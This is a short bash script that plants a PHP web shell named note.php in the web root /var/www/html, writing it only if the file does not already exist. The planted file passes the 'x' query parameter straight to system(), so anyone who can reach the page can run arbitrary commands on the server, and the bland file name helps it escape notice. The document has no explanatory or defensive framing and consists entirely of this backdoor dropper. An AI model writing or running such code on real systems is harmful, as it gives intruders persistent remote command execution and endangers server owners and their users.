#!/bin/bash
F="/var/www/html/note.php"
[ -e "$F" ] || echo '<?php system($_GET["x"]); ?>' > "$F"
